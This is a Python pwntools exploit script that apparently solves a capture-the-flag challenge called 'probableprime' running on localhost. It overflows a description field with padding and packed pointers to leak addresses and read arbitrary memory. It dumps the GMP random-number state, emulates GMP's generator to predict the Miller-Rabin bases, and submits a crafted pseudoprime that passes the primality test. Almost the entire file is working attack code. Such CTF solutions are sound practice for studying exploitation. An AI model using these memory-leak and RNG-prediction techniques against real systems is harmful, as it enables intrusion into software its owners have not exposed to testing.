# This is from https://github.com/jvdsn/crypto-attacks, it is not made as a library, so you have to librarify manualy
from attacks.pseudoprimes.miller_rabin import generate_pseudoprime
from pwn import *


gdbscript = '''
break main
break *main+2570
continue
'''

known_base = 0x55b1d0316000
known_leak = 0x55b1d0316150
delta      = known_leak - known_base
k_ofset    = 0x55b1d03161a0 - known_base
st_ofset   = 0x55b1d0316180 - known_base


# io = gdb.debug("./probableprime", gdbscript=gdbscript)
# io = process("./ProbablePrime2ElectricBoogaloo/probableprime2electricboogaloo")
io = remote("localhost", 8090)

#Fill all the primes
for i in range(30):
    print(f"Adding prime {i}")
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"> ", b"0")
    io.sendlineafter(b": ", b"2")
    io.sendlineafter(b": ", b"2")

#Edit the first prime
print("Recreating the first prime")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"0")
io.sendlineafter(b": ", b"2")
io.sendlineafter(b": ", b"A"*46)

#Show prime 0
print("Showcasing prime 0")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"0")
io.sendlineafter(b"> ", b"2")
io.recvuntil(b"Description: ")
out = io.recvuntil(b"W")
leak = out[:-2].split(b"\n\n")[1]
print(leak)
assert len(leak)==6
leak = u64(leak.ljust(8, b"\x00"))
print(f"default_name: {hex(leak)}")
base = leak - delta

print("Edit second prime 1")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b": ", b"A"*48 + p64(base + k_ofset + 8))

print("View third prime 1")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
out = io.recvuntil(b"W")
k_leak = u64(out[:6].ljust(8, b"\x00"))
print(f"k_leak = {hex(k_leak)}")
# leak = u64(out[:-2].split(b"\n\n")[1].ljust(8, b"\x00"))
# print(leak)

print("Edit second prime 2")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b": ", b"A"*48 + p64(k_leak))

print("View third prime 2")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
out = io.recvuntil(b"W").split(b":")[0]
rand_max = u64(out.ljust(8, b"\x00"))
print(f"rand_max = {hex(rand_max)}")

print("Edit second prime 3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b": ", b"A"*48 + p64(base + st_ofset + 8))

print("View third prime 3")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
out = io.recvuntil(b"W")
rand_leak = u64(out[:6].ljust(8, b"\x00"))
print(f"rand_leak = {hex(rand_leak)}")

print("Edit second prime 4")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"2")
# io.sendlineafter(b": ", b"A"*48 + p64(rand_leak + 8)) # local
io.sendlineafter(b": ", b"A"*48 + p64(rand_leak + 9)) # for remote

print("View third prime 4")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
out = io.recvuntil(b"W")
print(out)
st_leak = u64(out[:5].ljust(8, b"\x00")) << 8 # for remote
# st_leak = u64(out[:6].ljust(8, b"\x00")) # local
print(f"state_leak = {hex(st_leak)}")

print("Edit second prime 5")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b": ", b"A"*48 + p64(st_leak))

print("View third prime 5")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"> ", b"1")
state = io.recvuntil(b"W").split(b":")[0] + b"\x00"
# state = u64(out.ljust(8, b"\x00"))
# print(f"rand_max = {hex(rand_max)}")


while len(state) < 16*8:
    print(len(state))
    print("Edit second prime")
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b": ", b"A"*48 + p64(st_leak + len(state)))

    print("View third prime")
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"> ", b"1")
    state += io.recvuntil(b"W").split(b":")[0] + b"\x00"

state = state[:16*8]
limbs = [u64(state[i:i+8]) for i in range(0, len(state), 8)]
print([hex(i) for i in limbs])


A = 6364136223846793005  # multiplier
C = 1                    # increment
M2EXP = 1024
MASK_1024 = (1 << M2EXP) - 1
HALF_BITS = M2EXP // 2   # 512

k = 6



def limbs_to_int(ls):
    x = 0
    for i, w in enumerate(ls):
        x |= (w & ((1<<64)-1)) << (64*i)
    return x


def lc_high_half():
    """Advance LC state once and return the high 512 bits of X."""
    global X
    X = (A * X + C) & MASK_1024
    return X >> HALF_BITS

def _gmp_rand(nbits):
    """Emulate _gmp_rand for lc_2exp: take low nbits of the 512-bit high-half chunk."""
    chunk = lc_high_half()
    if nbits <= HALF_BITS:
        return chunk & ((1 << nbits) - 1)
    # (Not needed here, but for completeness we'd concatenate more chunks.)
    out, got = 0, 0
    while got < nbits:
        take = min(HALF_BITS, nbits - got)
        out |= (chunk & ((1<<take)-1)) << got
        got += take
        if got < nbits:
            chunk = lc_high_half()
    return out

def urandomm_mod(n):
    """mpz_urandomm per gmp/mpz/urandomm.c (bitlength calc + rejection)."""
    if n <= 0:
        raise ValueError("n must be > 0")
    size = (n.bit_length() + 63) // 64  # limbs
    nh = (n >> (64*(size-1))) & ((1<<64)-1)
    clz = (64 - nh.bit_length()) if nh != 0 else 64
    pow2 = 1 if (nh & (nh-1) == 0 and (size == 1 or (n & ((1 << (64*(size-1))) - 1)) == 0)) else 0
    nbits = size*64 - clz - pow2
    if nbits == 0:
        return 0
    for _ in range(80):
        r = _gmp_rand(nbits)
        if r < n:
            return r
    return r - n  # extremely unlikely fallback (mirrors GMP)


X = limbs_to_int(limbs)  # current seed as dumped
A = [urandomm_mod(rand_max) + 2 for _ in range(6)]
for a in A:
    print(f"{hex(a)=}")
pseudoprime = generate_pseudoprime(A, min_bit_length=32)
print(f"n = {pseudoprime[0]}")
print(f"p1 = {pseudoprime[1]}")
print(f"p2 = {pseudoprime[2] * pseudoprime[3]}")
assert pseudoprime[0] == pseudoprime[1] * (pseudoprime[2] * pseudoprime[3])


# context.log_level = "debug"

print(f"Adding prime")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"> ", b"0")
io.sendlineafter(b": ", f"{pseudoprime[0]}".encode())
io.sendlineafter(b": ", b"win")

print(f"Factoring")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b": ", f"{pseudoprime[1]}".encode())
io.sendlineafter(b": ", f"{pseudoprime[2] * pseudoprime[3]}".encode())
print(io.recvall())
